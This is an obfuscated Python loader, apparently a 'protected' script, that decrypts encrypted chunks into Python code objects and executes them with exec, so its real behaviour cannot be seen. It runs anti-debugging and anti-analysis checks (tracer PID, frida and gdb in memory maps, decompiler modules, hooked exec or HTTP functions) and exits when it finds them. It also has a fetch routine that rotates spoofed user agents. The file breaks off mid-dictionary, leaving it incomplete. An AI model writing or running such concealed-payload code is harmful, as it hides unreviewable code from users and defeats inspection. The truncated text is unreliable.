import os as _os,sys as _sys,base64 as _b64,subprocess as _sp
import hashlib as _hl,hmac as _hm,lzma as _lx,gc as _gc
import builtins as _bi,random as _rd,struct as _st
def _udahsabar92(_h,_c,_k):
 _e=bytes.fromhex(_h)
 return bytes(_a^_b for _a,_b in zip(_e,(_k*(len(_e)//len(_k)+1))[:len(_e)])).decode()
def _naonbang22(_h):return _udahsabar92(_h,"rt",_pk_rt)
def _coreshift44(_h):return _udahsabar92(_h,"sec",_pk_sec)
def _hexdrifter45(_h):return _udahsabar92(_h,"sys",_pk_sys)
_pk_rt=_pk_sec=_pk_sys=b"\x00"*16
not any(_v in _sys.version for _v in ['3.12', '3.13', '3.14']) and (print('Python version tidak cocok, install 3.12 / 3.13 / 3.14'),_sys.exit(1))
_msalt=bytes.fromhex('418e63704153f69212939fe62d3cbba84c2b86354b4686ffc0cc865dacc6ffe8')
class _LicMgr:
 def __init__(self,k,v):self.key=k;self._v=v;self._tok=None
 def _hash(self):
  import hashlib
  return hashlib.sha256((self.key+self._v).encode()).hexdigest()
 def issue(self):self._tok=self._hash()[:16];return self
 def validate(self):return bool(self._tok) and len(self._tok)==16
class _LicValidator:
 def __init__(self,m):self._m=m
 def run(self):return self._m.issue().validate()
_lic_sys=_LicValidator(_LicMgr(__import__("platform").node(),"prot_v2"))
_lic_ok=_lic_sys.run()
class _TokCache:
 _store={}
 @classmethod
 def set(cls,k,v,ttl=3600):
  import time;cls._store[k]=(v,time.time()+ttl)
 @classmethod
 def get(cls,k):
  import time;e=cls._store.get(k)
  if e and time.time()<e[1]:return e[0]
  cls._store.pop(k,None);return None
_TokCache.set("sess",__import__("hashlib").md5(str(_lic_ok).encode()).hexdigest(),7200)
_sess_ok=_TokCache.get("sess") is not None
class _CfgLoader:
 _d={"mode":"secure","level":3,"retry":2}
 def __init__(self):self._c=dict(self._d)
 def get(self,k,d=None):return self._c.get(k,d)
 def merge(self,u):self._c.update({k:v for k,v in u.items() if k in self._d})
 def fp(self):
  import hashlib,json
  return hashlib.sha256(json.dumps(self._c,sort_keys=True).encode()).hexdigest()[:8]
_cfg=_CfgLoader()
_cfg.merge({"level":3 if _lic_ok else 1})
_cfg_fp=_cfg.fp()
class _AuditLog:
 _buf=[]
 @classmethod
 def log(cls,ev,ok):
  import time;cls._buf.append({"t":int(time.time()),"ev":ev,"ok":ok})
  if len(cls._buf)>32:cls._buf=cls._buf[-32:]
 @classmethod
 def ok_count(cls):return sum(1 for e in cls._buf if e["ok"])
_AuditLog.log("lic",_lic_ok)
_AuditLog.log("sess",_sess_ok)
_audit_pass=_AuditLog.ok_count()>=1
class _IntegrityCheck:
 @staticmethod
 def sign(data):
  import hashlib
  return hashlib.sha256(str(data).encode()).hexdigest()[:12]
 @staticmethod
 def verify(data,sig):
  import hashlib
  return hashlib.sha256(str(data).encode()).hexdigest()[:12]==sig
_ic_sig=_IntegrityCheck.sign(_cfg_fp)
_ic_ok=_IntegrityCheck.verify(_cfg_fp,_ic_sig)
def _jangandibongkar62(_k,_l):
 _o=bytearray()
 _c=0
 while len(_o)<_l:
  _o+=_hl.sha256(_k+_st.pack(">Q",_c)).digest()
  _c+=1
 return bytes(_o[:_l])
def _cobaajadulu17(_d,_k,_n,_mk,_sid):
 _ek=_hl.sha256(_k+_n+_sid).digest()
 _exp=_hm.new(_k,_sid+_n+_d,_hl.sha256).digest()
 _macok=_exp==bytes.fromhex(_mk)
 if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373b49e06dff8ca0db38e26978133abd'), _sid, "OK" if _macok else "FAIL")
 if not _macok:
  if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373b49e06dff8c9ad923f32e473b0de6005e78d945d68cb4d630f725157a34c6305e66dc59cfcda7d43fbf65153610e61e536fdc4bcf8cb7d230e42851330aee49'), _sid)
  _sys.exit(4)
 _ks=bytearray(_jangandibongkar62(_ek,len(_d)))
 _dec=bytearray(_a^_b for _a,_b in zip(_d,_ks))
 try:
  import ctypes as _cw
  _cw.memset((_cw.c_char*len(_ks)).from_buffer(_ks),0,len(_ks))
 except:
  for _p in [0xFF,0x00,0xAA]:
   for _i in range(len(_ks)):_ks[_i]=_p
 del _ks,_ek,_exp;_gc.collect()
 return bytes(_dec)
def _xencode35():
 _o=bytearray()
 _o+=_b64.b64decode('CnfS+5oE0Pk=')
 _o+=bytes.fromhex('1a8a1a76eddbde6e')
 _o+=bytes.fromhex('ac46381b83ec1502')
 _o+=_b64.b85decode('hWjLso6+h<')
 return bytes(_o)
_hayolodecoder19=[bytes.fromhex(_s) for _s in ['7d0f3c30b7ec4285374899acd7a2111fd28683c5b20edb4c512d7d8f83891ece','987dfd6c8b89f67459049733cf45ceaec1c136da919a5822c846465838fb0622']]
_stg_lbl=['s0', 's1']
_encrypted52=bytearray(_xencode35())
_byteflux18=bytes(_encrypted52)
for _ki,_ks in enumerate(_hayolodecoder19):
 _byteflux18=_hm.new(_byteflux18,_ks+_stg_lbl[_ki].encode(),_hl.sha256).digest()
_encrypted52=bytearray(_byteflux18)
del _byteflux18
_pk_rt =_hm.new(bytes(_encrypted52),b"pool_rt", _hl.sha256).digest()[:16]
_pk_sec=_hm.new(bytes(_encrypted52),b"pool_sec",_hl.sha256).digest()[:16]
_pk_sys=_hm.new(bytes(_encrypted52),b"pool_sys",_hl.sha256).digest()[:16]
_khok=_hm.new(bytes(_encrypted52),bytes(_encrypted52),_hl.sha256).hexdigest()=='142a23f27b9e19c9431ba6ce4b1426505d1953cf98db8ebd11d70afb430d30ca'
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373b49e06dff8cb8d22ef521543b17a7051b79dc4cdb96'), "OK" if _khok else "FAIL")
not _khok and (print("[ ERROR ] Verifikasi build gagal (key mismatch)."),_sys.exit(3))
_driftkey25=bytearray(_hm.new(bytes(_encrypted52),b"build_key",_hl.sha256).digest())
if _os.environ.get("OBF_DEBUG", "0") == "1":
 import faulthandler as _fh; _fh.enable()
 print("="*55)
 print(_naonbang22('dc373b49e06dff8c9cf511c31a76132dc8215e7d8204928c3137c3b60d7c133ec93c2d5ffc6982e19cf312'))
 print(_naonbang22('dc373b49e06dff8cb5d622fa3d5d3317e31f1b79954bc9d8bad17774c9a1720ae214186ac046d68cb2dc36f86941370baa070c6ad64f'))
 print("="*55)
 import platform as _plat
 print(_naonbang22('dc373b49e06dff8c83ce23fe265b68'), _sys.version.split()[0])
 print(_naonbang22('dc373b49e06dff8c83db36e22f5a2014bd'), _plat.machine(), _plat.system())
 print(_naonbang22('dc373b49e06dff8c92c534fe73'), _plat.architecture()[0])
 print("="*55)
 print(_naonbang22('dc373c4ce80af99dfc8e0ab60a7d173acc233142fb7e988c9ada27f93b41725fa7051b79c643cdc2f3d43ff32a5e729b07e75e44fe'))
_corephantom25=[]
def _phantomvault39():
 global _corephantom25
 import builtins as _bx,types as _tx
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _orig = _bx.__dict__.get("exec")
 if _DEBUG: print(_naonbang22('dc373b49e06dff8cb6cf32f569412b09e249'), type(_orig))
 _ok = isinstance(_orig,_tx.BuiltinFunctionType)
 _corephantom25.append("EXECOK" if _ok else "EXECBAD")
 if _DEBUG: print(_naonbang22('dc373b49e06dff8cb6cf32f573'), "OK" if _ok else "FAIL (diam-diam direkam)")
def _vaultshift76():
 global _corephantom25
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _trace_ok = True
 try:
  _trace = _sys.gettrace()
  if _DEBUG: print(_naonbang22('dc373b49e06dff8cb4d223e23b54311cbd'), _trace)
  _trace_ok = _trace is None
 except Exception as _e:
  if _DEBUG: print(_naonbang22('dc373b49e06dff8cb4d223e23b54311ca7362648f07af6e59cf96d'), _e)
  _trace_ok = False
 _corephantom25.append("TRACEOK" if _trace_ok else "TRACEBAD")
 if _DEBUG: print(_naonbang22('dc373b49e06dff8cb4d223e23b54311cbd'), "OK" if _trace_ok else "FAIL (diam-diam direkam)")
 _bm=["pydevd","debugpy","bdb","pdb","rpdb","thxyzz404","pycdc","decompyle3","uncompyle6"]
 _mod_ok = True
 try:
  _found = [m for m in _bm if m in _sys.modules]
  if _DEBUG: print(_naonbang22('dc373b49e06dff8cbed833e325502143'), _found if _found else "OK")
  _mod_ok = not _found
 except Exception as _e:
  if _DEBUG: print(_naonbang22('dc373b49e06dff8cbed833e325502159c22b3d4ee57eebe39d8d'), _e)
  _mod_ok = False
 _corephantom25.append("MODOK" if _mod_ok else "MODBAD")
 if _DEBUG: print(_naonbang22('dc373b49e06dff8cbed833e325502143'), "OK" if _mod_ok else "FAIL (diam-diam direkam)")
 if _DEBUG and "EXECOK" not in _corephantom25: print(_naonbang22('dc373b49e06dff8cbad923f32e473b0dfe533f31956ce3e59f977ff220543f54e31a1f66954ecbdeb6dc36fb60'))
def _zdecode77():
 global _corephantom25
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _req_ok = True
 try:
  import requests as _rq,types as _tq,inspect as _ins
  _m=_rq.sessions.Session.request
  if isinstance(_m,_tq.FunctionType):
   _s=_ins.getfile(_m);_rf=_ins.getfile(_rq.sessions.Session)
   _req_ok = (_s==_rf)
  if _DEBUG: print(_naonbang22('dc373b49e06dff8ca1d226e32c46260abd'), "OK" if _req_ok else "FAIL (diam-diam direkam)")
 except Exception as _e:
  if _DEBUG: print(_naonbang22('dc373b49e06dff8ca1d226e32c46260aa7362648f07af6e59cf96d'), _e)
  _req_ok = False
 _corephantom25.append("REQOK" if _req_ok else "REQBAD")
 _http_ok = True
 try:
  import urllib.request as _uq,http.client as _hcq,types as _tq2,inspect as _ins2
  for _fn,_owner,_label in ((_uq.urlopen,_uq,"urllib.urlopen"),(_hcq.HTTPConnection.request,_hcq.HTTPConnection,"http.client"),(_hcq.HTTPSConnection.request,_hcq.HTTPSConnection,"https.client")):
   if isinstance(_fn,_tq2.FunctionType):
    _s2=_ins2.getfile(_fn);_of=_ins2.getfile(_owner)
    if _s2!=_of:
     _http_ok = False
     if _DEBUG: print(_naonbang22('dc373b49e06dff8cbbd838fd6941370be3160a6ede59cb8ca3d633f773'), _label)
  if _DEBUG and _http_ok: print(_naonbang22('dc373b49e06dff8ca6c53bfa20577d11f3070e25d646cbc9bdc36db6067e'))
 except Exception as _e:
  if _DEBUG: print(_naonbang22('dc373b49e06dff8ca6c53bfa20577d11f3070e25d646cbc9bdc377d311761729d33a31458f'), _e)
  _http_ok = False
 _corephantom25.append("HTTPOK" if _http_ok else "HTTPBAD")
 if _DEBUG and ("TRACEOK" not in _corephantom25 or "MODOK" not in _corephantom25): print(_naonbang22('dc373b49e06dff8cbad923f32e473b0dfe533c31956ce3e59f977ff220543f54e31a1f66954ecbdeb6dc36fb60'))
_cipherwall33=_hl.sha256(__import__("json").dumps([[str(x) for x in _phantomvault39.__code__.co_consts],list(_phantomvault39.__code__.co_names),list(_phantomvault39.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
_mimpikamu35=_hl.sha256(__import__("json").dumps([[str(x) for x in _vaultshift76.__code__.co_consts],list(_vaultshift76.__code__.co_names),list(_vaultshift76.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
_aduhbang64=_hl.sha256(__import__("json").dumps([[str(x) for x in _zdecode77.__code__.co_consts],list(_zdecode77.__code__.co_names),list(_zdecode77.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_naonbang22('dc373c4ce80af99efc8e0ab60a7d173acc233142fb7e988c80c325ff27527209e81c122b930acbc2a7d230e420412b59e41b1b68de5982c8b6d13ef82c51729b07e75e44fe'))
def _ghostmode98(_bk):
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 try:
  _corephantom25.append(_cipherwall33)
  _corephantom25.append(_mimpikamu35)
  _corephantom25.append(_aduhbang64)
 except Exception:
  _corephantom25.append("SELFHASH_ERR")
 if _DEBUG: print(_naonbang22('dc373b49e06dff8cb0df32f5225c3c1ea71a107fd04dd0c5a7ce77f13b542211a95d50'))
 _fps = bytes.fromhex('3f15a1ea253b0f1c69e45f786373e4b0')
 _fpb = "|".join(_corephantom25).encode()
 if _DEBUG: print(_naonbang22('dc373b49e06dff8cb5de39f12c47220bee1d0a2b9d5ec7debed624e32215211ceb155363d459ca85e9'), _fpb[:60])
 if _DEBUG and _fpb != b'EXECOK|TRACEOK|MODOK|REQOK|HTTPOK|657e5b182ac5f7a6649df63e49d38c4a6fd0203f5b046d05520f1d5f3a2a601f|0dcb431ab34f7d2a2fd508b22c50d65b04f4726659a23a933358edbe328e3e39|454ef7c550dca01cc32673f3baeb7bb3ab256726d366bec31cd6d9db8e66476a': print(_naonbang22('dc373b49e06dff8cb5de39f12c47220bee1d0a2bf863f1e192e314de69186c59e215186ed65ecbdab6973cf330153312e61d5e78d446c3c4ff9733f32a5a2b59e6181f65954ecbdcb2dc36ff'))
 _proof = _hm.new(_fps, _fpb, _hl.sha256).digest()
 _ebk = _hm.new(bytes(_bk), _proof, _hl.sha256).digest()
 if _DEBUG: print(_naonbang22('dc373b49e06dff8cb6d131f32a413b0fe253156ecc0ac6c9a1de21f32d157a14f21d1960dc4482ceb6d936e465153f0ce9141562db0ad6c5b7d63cbf'))
 return bytearray(_ebk)
def _layertwo29(_obj,_ns):
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_naonbang22('dc373b49e06dff8c96cf32f53c413b17e0530e6acc46cdcdb79979b8'))
 try:
  if _DEBUG:
   print(_naonbang22('dc373b49e06dff8c8cd835fc69412b09e249'), type(_obj))
   print(_naonbang22('dc373b49e06dff8c8cd835fc69513b0bbd'), [x for x in dir(_obj) if not x.startswith("_")][:10])
   print(_naonbang22('dc373b49e06dff8c8cd835fc676a0d1aeb120d78ea7598'), _obj.__class__)
   _ccn=_coreshift44('86ba47f4aad10dfa3b')
   if hasattr(_obj, _ccn):
    print(_naonbang22('dc373b49e06dff8cb0d808f5265b210df449'), getattr(_obj,_ccn))
    print(_naonbang22('dc373b49e06dff8cb0d808f82858370abd'), _obj.co_names)
    print(_naonbang22('dc373b49e06dff8cb0d808f020593717e61e1b31'), _obj.co_filename)
    print(_naonbang22('dc373b49e06dff8cb0d808f828583743'), _obj.co_name)
    print(_naonbang22('dc373b49e06dff8cb0d808f526513759ef160631'), _obj.co_code.hex()[:100])
  _ns.setdefault("__builtins__", __import__("builtins"))
  _ns.setdefault("__name__", "__main__")
  _ns.setdefault("__file__", __file__)
  exec(_obj, _ns)
  if _DEBUG: print(_naonbang22('dc373b49e06dff8cb6cf32f573151d32'))
  _sys.stdout.flush()
  import sys
  if _DEBUG: print(_naonbang22('dc373b49e06dff8ca0c333f93c41721feb060d63d04e'))
 except Exception as _e:
  if _DEBUG: print(_naonbang22('dc373b49e06dff8cb6cf32f569700a3ac2232a42fa6498'), _e)
  import traceback; traceback.print_exc()
  _sys.exit(2)
 try: del _obj,_ns
 except: pass
 _gc.collect()
def _vaultlock47():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _results = []
 _clean = True
 try:
  _trace = _sys.gettrace()
  if _DEBUG: _results.append((_naonbang22('c0362a5fe76be1e9e9'), _trace))
  if _trace is not None:
   if _DEBUG: _results.append((_naonbang22('c0362a5fe76be1e9e9'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_naonbang22('c0362a5fe76be1e9f3f20fd50c650630c83d44'), _e))
  _clean = False
 try:
  _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
  _tracerpid = 0
  for _ln in _r.stdout.splitlines():
   if _coreshift44('b1a779f4a0cd2ee72c') in _ln:
    _tracerpid = int(_ln.split(":")[-1].strip())
    break
  if _DEBUG: _results.append((_naonbang22('d3213f48f078f2e5978d'), _tracerpid))
  if _tracerpid != 0:
   if _DEBUG: _results.append((_naonbang22('d3213f48f078f2e5978d'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_naonbang22('d3213f48f078f2e5979712ce0a70022dce3c3031'), _e))
 try:
  _r=_sp.run(["cat","/proc/self/maps"],capture_output=True,text=True,timeout=2)
  _bad=["frida","gdb","lldb","r2pipe","radare","pydevd","debugpy"]
  _found = [b for b in _bad if b in _r.stdout.lower()]
  if _DEBUG: _results.append((_naonbang22('ca322e588f'), _found if _found else "OK"))
  if _found:
   if _DEBUG: _results.append((_naonbang22('ca322e588f'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_naonbang22('ca322e58956ffaef96e703df067b68'), _e))
 try:
  _found = False
  for _fd in _os.listdir("/proc/self/fd"):
   try:
    _link = _os.readlink(f"/proc/self/fd/{_fd}")
    if _coreshift44('83a771f3a4') in _link.lower():
     _found = True; break
   except: pass
  if _DEBUG: _results.append((_naonbang22('c13744'), "FOUND" if _found else "OK"))
  if _found:
   if _DEBUG: _results.append((_naonbang22('c13744'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_naonbang22('c1375e4eed69e7fc87fe18d873'), _e))
 if _DEBUG:
  print("="*55)
  print(_naonbang22('dc373b49e06dff8c92f903df6471173bd2345e59e064f6e59ef277c40c660735d32044'))
  for _rl,_rv in _results: print(f"  ", _rl, _rv)
  print("="*55)
 return _clean
def _protectedbro38():
 import time as _tm,threading as _th,builtins as _bx,types as _tx
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 while True:
  try:
   _tm.sleep(_rd.uniform(2,5))
   try:
    if _sys.gettrace() is not None:
     if _DEBUG: print(_naonbang22('dc373b49e06dfff79ef819df1d7a0024a7141b7fc158c3cfb69711d700797e59f3160c66dc44c3d8bad930'))
     _os._exit(7)
   except Exception: pass
   try:
    _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
    for _ln in _r.stdout.splitlines():
     if _coreshift44('b1a779f4a0cd2ee72c') in _ln and int(_ln.split(":")[-1].strip())!=0:
      if _DEBUG: print(_naonbang22('dc373b49e06dfff79ef819df1d7a0024a7270c6ad64fd0fcbad377d0087c1e55a7071b79d843cccda7de39f1'))
      _os._exit(7)
   except Exception: pass
   try:
    _bm=["pydevd","debugpy","bdb","pdb","rpdb","frida","thxyzz404"]
    if any(_m in _sys.modules for _m in _bm):
     if _DEBUG: print(_naonbang22('dc373b49e06dfff79ef819df1d7a0024a71e116fc046c78c95f61eda6515261cf51e1765d45ecbc2b4'))
     _os._exit(7)
   except Exception: pass
   try:
    if not isinstance(_bx.__dict__.get("exec"),_tx.BuiltinFunctionType):
     if _DEBUG: print(_naonbang22('dc373b49e06dfff79ef819df1d7a0024a716066ed60acac3bcdc77d0087c1e55a7071b79d843cccda7de39f1'))
     _os._exit(7)
   except Exception: pass
   if _DEBUG: print(_naonbang22('dc373b49e06dfff79ef819df1d7a0024a7071768de0aede7'))
  except SystemExit: raise
  except Exception: pass
def _bytemagic31(_t):
 import time as _tm
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 while True:
  _tm.sleep(_rd.uniform(3,6))
  if not _t.is_alive():
   if _DEBUG: print(_naonbang22('dc373b49e06dfff784f603d501711d3eda531364db43d6c3a19723fe3b50331da71e1f7fdc0682d8b6c53aff27542610e914'))
   _os._exit(7)
def _santuyy20():
 import threading as _th
 _t1=_th.Thread(target=_protectedbro38,daemon=True); _t1.start()
 _t2=_th.Thread(target=_bytemagic31,args=(_t1,),daemon=True); _t2.start()
def _bytenull10(_b):
 try:
  import ctypes as _cw
  _cw.memset((_cw.c_char*len(_b)).from_buffer(_b),0,len(_b))
 except:pass
 for _p in [0xFF,0x00,0xAA,0x55,0x00]:
  for _i in range(len(_b)):_b[_i]=_p
 _gc.collect()
def _shadowexec53(_url):
 import urllib.request as _ur,ssl as _sl,random as _rr,time as _tm
 _ctx=_sl.create_default_context()
 _ctx.verify_mode=_sl.CERT_REQUIRED
 _ctx.check_hostname=True
 try:_ctx.minimum_version=_sl.TLSVersion.TLSv1_2
 except:pass
 try:_ctx.set_ciphers("ECDH+AESGCM:ECDH+CHACHA20:DHE+AESGCM:!aNULL:!eNULL:!MD5:!RC4")
 except:pass
 _uas=['Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/124.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 14; Redmi Note 13) AppleWebKit/537.36 Chrome/123.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 12; POCOPHONE F1) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 Chrome/122.0.0.0 Mobile Safari/537.36']
 _ua=_rr.choice(_uas)
 _jit=_rr.uniform(0.2,1.5);_tm.sleep(_jit)
 _hdrs=[("User-Agent",_ua),("Accept","text/plain,*/*;q=0.9"),
  ("Accept-Language","id-ID,id;q=0.9"),("Connection","keep-alive"),("Cache-Control","no-cache")]
 _rr.shuffle(_hdrs)
 _req=_ur.Request(_url)
 for _hn,_hv in _hdrs:_req.add_header(_hn,_hv)
 try:
  with _ur.urlopen(_req,context=_ctx,timeout=15) as _resp:return _resp.read()
 except Exception:return None
def _siapasih42(_d,_p):
 _t=_d[_p];_p+=1
 if _t==0:return None,_p
 if _t==1:return True,_p
 if _t==2:return False,_p
 if _t==3:return _st.unpack_from(">q",_d,_p)[0],_p+8
 if _t==4:return _st.unpack_from(">d",_d,_p)[0],_p+8
 if _t==5:
  r,i=_st.unpack_from(">dd",_d,_p);return complex(r,i),_p+16
 if _t==6:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  return _d[_p:_p+_n].decode(),_p+_n
 if _t==7:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  return bytes(_d[_p:_p+_n]),_p+_n
 if _t==8:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _it=[]
  for _ in range(_n):
   _v,_p=_siapasih42(_d,_p);_it.append(_v)
  return tuple(_it),_p
 if _t==9:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _it=[]
  for _ in range(_n):
   _v,_p=_siapasih42(_d,_p);_it.append(_v)
  return frozenset(_it),_p
 if _t==10:
  _co,_p=_layerthree52(_d,_p);return _co,_p
 if _t==11:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _sid=_d[_p:_p+_n].decode();_p+=_n
  return _cantberecode24(_sid),_p
 if _t==12:
  _a,_p=_siapasih42(_d,_p);_b,_p=_siapasih42(_d,_p);_c,_p=_siapasih42(_d,_p)
  return slice(_a,_b,_c),_p
 if _t==13:
  return Ellipsis,_p
 return None,_p
def _dstr(_d,_p):
 _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
 return _d[_p:_p+_n].decode(),_p+_n
def _dstup(_d,_p):
 _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _it=[]
 for _ in range(_n):
  _s,_p=_dstr(_d,_p);_it.append(_s)
 return tuple(_it),_p
def _layerthree52(_d,_p):
 import types as _tp
 _ac,_pc,_kc,_nl,_ss,_fl,_fl1=_st.unpack_from(">iiiiiii",_d,_p);_p+=28
 _cn=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _cs=bytes(_d[_p:_p+_cn]);_p+=_cn
 _ln=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _lt=bytes(_d[_p:_p+_ln]);_p+=_ln
 _en=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _et=bytes(_d[_p:_p+_en]);_p+=_en
 _nm,_p=_dstup(_d,_p)
 _vn,_p=_dstup(_d,_p)
 _fv,_p=_dstup(_d,_p)
 _cv,_p=_dstup(_d,_p)
 _fn,_p=_dstr(_d,_p)
 _na,_p=_dstr(_d,_p)
 _qn,_p=_dstr(_d,_p)
 _nco=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _co_list=[]
 for _ in range(_nco):
  _v,_p=_siapasih42(_d,_p);_co_list.append(_v)
 try:
  def _tmpl(): pass
  _kw=dict(co_argcount=_ac,co_posonlyargcount=_pc,co_kwonlyargcount=_kc,
   co_nlocals=_nl,co_stacksize=_ss,co_flags=_fl,co_firstlineno=_fl1,
   co_consts=tuple(_co_list),co_names=_nm,co_varnames=_vn,
   co_freevars=_fv,co_cellvars=_cv,co_filename=_fn,co_name=_na)
  try: _kw["co_qualname"]=_qn
  except: pass
  try: _kw["co_linetable"]=_lt
  except: pass
  try: _kw["co_exceptiontable"]=_et
  except: pass
  try: _kw["co_code"]=_cs
  except: pass
  _obj=_tmpl.__code__.replace(**_kw)
 except Exception:
  _obj=_tp.CodeType(_ac,_pc,_kc,_nl,_ss,_fl,_cs,tuple(_co_list),_nm,_vn,_fn,_na,_qn,_fl1,_lt,_et,_fv,_cv)
 _co_list.clear();del _co_list,_cs,_lt,_et;_gc.collect()
 return _obj,_p
def _cantberecode24(_sid):
 _sl_db={'f85ce66cedb64f6f': {'chunks': ['^tuzEqf3i8(<Cv5Ab@|rm2oWN=hV-Ye1EEUi)sTK+HsYv6@r#PKd^keHhH2x`bBH{nm{NfHp', '7c(we%^)MQ57QV2~Po79=;+)=g%B^xs}^a1F-BD5dLt&BO8ADRyguR0rz3CVVE$Iu%y-62~I', '1Ikj<yVZStizQdIv8V==IVg2aEJz3G)n&hD2X_{UWGu|EV^sP{_C(cCw;dwwfNPa$U2OXu#+', 'OIlq0j2N9V;%3CGw8M<#H&~m3r7dUo8!gx)v3`+IBT=bu{VF<idn`Kl7*G23JhkOp&(_1-=j', 'l-?>B)41q+Ok&g!Cx&vUrM*h@JbHTouIH6eRAC;onM`^%i8=x->eD{|Q|oUtEUD6UFgkQviq', 'jFTkxLI~p7O_nZVTJ;ZBD=6FoKjzeGJH?|P_;XBmLbwG5p;SJJ?t7iEArz#m&9T@xxAs-tg4', '_2_qIY<uYOfF|JUhJ!V3C1iciIwYM6hEhjrL9J%|P?$pIzzc-4yf5=>uUAOuRAnlXXP!!{@>', 'r$OlD6E)|>fANNGp?WUUa?L7}bb^dkvJ)@zXUJCWj!z#44qRzcfk<zY@QSl<T6NpY2?KJ}p_', 'v%oD^McaX7}N?Ph74*<>u0XN%O0j@T~IViOvxdiaGW-uxb`wezyCrVe7N}o_#k3n_TyMy'], 'nonce': 'f3aa5c0c0c69c3b1de673553cd1833df', 'mac': 'd8314e565ae41611b255ef85ce5c992c2e7f8ef143a3c319246373ca5db4c4f9', 'salt': '844ce7565a7f32364abe6b12ab7875f1', 'parent': 'e7c82999e7e7b3a0', 'nested': []}, '302a0b3788bc0c67': {'chunks': ['E!mmCn|Qx6Mje-g$`?t;G6kidh@aKJyqBX%x{xEf+BS_=EF8YTsi+6HSH=e!3b^qyt0jdqZ5', 'KDN`X+&W`PiDmyrw)bQEz8@L5MsD75TnEI5T*8{ZOI7PwE?RN9|)1E2)cNEeJW$O31*@#3^v', 'uh(J3bKnRHKe%d1@craKgVxV#1Iqu9ilU=`|)KN(!;!~mhPAeG<X*a{WkxtDafyyT~*#z^-#', 'VGaog_yrlTi){+9C0HyFG+zz5bfK7SsD`}4J6yeaAW#Wfu+>ehdXwBc#I{IB^U5;V8PDXqh4', 'Aho4@KOjvb!9BI}AFS@TB(J1CD{X4Wn+DW<=c^A;e)vswq}4aJ8^wpF)M>k4^hin%9*Y+W>I', 'RbDMKn>b%nAE3Pu%FnpOsSl<XU4(-k9l9)NSi0{xg~^G?2r`}F`KmRphl-xSlJ?dlv=w#G9i', '%KG<OsJd=VdGb{p~Ohv}wp*o=hwL+BNKe!Ct^K$4YWy5i%k~e|;FAl$QA2K}o#?6MTcZ)ktK', 'xsFtrC0rU15M(VYkUwl7~vr(*%NJpPs&jM3Wns@*DlBWZ|(Ex5bE7e+g5RUlbd9M}4UponV+', 'iy+aKlAR_RZX;RJrcX6x0E^u2jc?W`Y^%f26wKj46#{{1)GSUlg*Kyr-yLAb;0TSJ!-a4QC!', '!P>^h|;NcEmJY!wxI&yUb}0ObJ8X;u!>TS=nR5H*i%#KN)uluS@zg|-359$6!yg<#|BUtCNZ', '$%NQ*#P1Q6EO>FOP<hCmL8<7n?po6ADm``VGXe$0<4{%!?TVutx(_VWG;#@IgO42(eO`};X#', '}U7EG$KeRlcocmPbxAHEn@D;t+9|fxYnARD5ke&QOWkSRo41L$H(g%cn&3M06a%7u=;cCq%>', 'e|Ga6M_H54R$)JWnQq`*#s&{!EQ8j0}1FiJg@DUbffhiDh=G_75Ld3p>xrC;b(8!iL%;Jrc#', '@h)CSin8D`TpV(#_ppFv(*_2Nvn(%`0~R^D)|Ft1>%{1*=nSL8_^S61Ko~@rZY6(mpZZ?(#=', 'w?MCZ<|AE6k@Ij7737|?PkEw9uWh&FV@(G9|1w8fOq5mBwcGrOPQmMSB!{V6gAyn0rkwFzTA', 'sJMyfHqf^f+=xcGQ+H`3|BNs9UdDm!LgxeCJLpvM53)Zq*~<QGl`f)k_V83aadf>5P9&arjo', 'Q*q9iH`!98Q`*+Cy!#)C;bpGj>JOYD=V>_@sm?nm#ND9V>F4RfZYB=UvKgEsvNlv%2PtBQ9<', '84D;kt6#SWJC@LU+QSMn?a%Hjpv1{{T2uZpAa>y*-=LH~+5ySO0@BT*aYX(wx-<AQ7FidRW<', 'k|3#kjxQ64noCTy~PB@nWpL6Bl-lvCJTbhY2OUPK*d_kn&U=scsoOJruJ3Ys%Cr)-xfkXuXG', '4_VMc}WBBd08l<)d0L@1#n(0fSv^tHKDMmZVmFXPN(henJyBiOIGk6$pepGp;0-8U2+myK%z', '#;NEI7fLhmR}KJcKDM^TzZR{w^?1$HUqZfBnY05^(Ju88*0J9o3?lng0knY6CRdBw_D*F(#a', 